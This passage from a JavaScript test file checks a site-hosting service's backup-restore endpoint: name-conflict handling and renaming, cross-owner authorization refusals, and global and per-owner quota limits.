  const pages = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const original = (await pages.uploadHtmlSite('<html><body>conflict original</body></html>', { name: 'conflict-demo', owner: 'alice' })).site;
  const backupBuf = await pages.exportSiteBackup(original.id);

  const post = (query = '') => api(baseUrl, `/v1/sites/restore${query}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/zip' },
    body: backupBuf,
  });

  let res = await post();
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'site_name_conflict');
  assert.equal((await pages.listSites()).sites.length, 1);
  const originalAfterConflict = (await pages.getSite(original.id)).site;
  assert.equal(originalAfterConflict.name, 'conflict-demo');

  res = await post('?name=conflict-fresh');
  assert.equal(res.status, 201, JSON.stringify(res.json));
  assert.equal(res.json.site.name, 'conflict-fresh');
  assert.notEqual(res.json.site.id, original.id);
  assert.equal(res.json.restored.renamed, false);

  res = await post();
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'site_name_conflict');

  res = await post('?rename=1');
  assert.equal(res.status, 201, JSON.stringify(res.json));
  assert.equal(res.json.site.name, 'conflict-demo (restored)');
  assert.equal(res.json.restored.renamed, true);
  assert.equal(res.json.restored.requestedName, 'conflict-demo');

  res = await post('?rename=1');
  assert.equal(res.status, 201, JSON.stringify(res.json));
  assert.equal(res.json.site.name, 'conflict-demo (restored 2)');
  assert.equal(res.json.restored.renamed, true);

  res = await post('?name=conflict-fresh');
  assert.equal(res.status, 409);
  assert.equal(res.json.error.code, 'site_name_conflict');

  res = await post('?name=conflict-fresh&rename=1');
  assert.equal(res.status, 201, JSON.stringify(res.json));
  assert.equal(res.json.site.name, 'conflict-fresh (restored)');

  const sites = (await pages.listSites()).sites;
  assert.equal(sites.length, 5);
  assert.equal(new Set(sites.map((s) => s.name)).size, 5);
  const stillOriginal = (await pages.getSite(original.id)).site;
  assert.equal(stillOriginal.name, 'conflict-demo');
  assert.equal(stillOriginal.currentVersion, 1);
});

test('SCN-BACKUP-RESTORE-AUTH: 恢复的 owner 归属、跨 owner 越权与配额边界', async (t) => {
  const { baseUrl, config, dir } = await startTestServer(t, { maxSites: 3 });
  assert.equal(config.maxSites, 3);
  const pages = createPagesClient({ baseUrl, token: TEST_TOKEN });
  const siteA = (await pages.uploadHtmlSite('<html><body>alpha source</body></html>', { name: 'alpha-src', owner: 'alpha' })).site;
  const siteB = (await pages.uploadHtmlSite('<html><body>beta source</body></html>', { name: 'beta-src', owner: 'beta' })).site;
  const backupA = await pages.exportSiteBackup(siteA.id);
  const backupB = await pages.exportSiteBackup(siteB.id);
  const alphaTokenRes = await pages.createApiToken({ name: 'alpha-writer', scopes: ['sites:write', 'sites:read'], owner: 'alpha' });
  const alphaToken = alphaTokenRes.token.token;

  const restoreAs = (token, zip, query = '') => api(baseUrl, `/v1/sites/restore${query}`, {
    method: 'POST',
    token,
    headers: { 'Content-Type': 'application/zip' },
    body: zip,
  });

  let res = await restoreAs(alphaToken, backupA, '?name=alpha-restored');
  assert.equal(res.status, 201, JSON.stringify(res.json));
  assert.equal(res.json.site.owner, 'alpha');
  assert.equal(res.json.site.name, 'alpha-restored');
  assert.equal((await pages.listSites()).sites.length, 3);

  res = await restoreAs(alphaToken, backupB, '?name=beta-attempt');
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden_owner');
  assert.equal((await pages.listSites()).sites.length, 3);

  res = await restoreAs(alphaToken, backupA, '?name=alpha-to-beta&owner=beta');
  assert.equal(res.status, 403);
  assert.equal(res.json.error.code, 'forbidden_owner');
  assert.equal((await pages.listSites()).sites.length, 3);

  // global site quota reached (3/3)
  res = await restoreAs(TEST_TOKEN, backupB, '?name=beta-over-quota');
  assert.equal(res.status, 429);
  assert.equal(res.json.error.code, 'quota_exceeded');
  assert.equal((await pages.listSites()).sites.length, 3);

  // owner quota: delta has maxSites=0
  res = await api(baseUrl, '/v1/quotas/delta', { method: 'PUT', json: { max_sites: 0 } });
  assert.equal(res.status, 200, JSON.stringify(res.json));
  res = await restoreAs(TEST_TOKEN, backupA, '?name=delta-restore&owner=delta');
  assert.equal(res.status, 429);
  assert.equal(res.json.error.code, 'quota_exceeded');
  assert.equal((await pages.listSites()).sites.length, 3);
  const tmpEntries = await fsp.readdir(path.join(dir, 'tmp')).catch(() => []);
  assert.deepEqual(tmpEntries.filter((n) => n.startsWith('restore-')), []);
});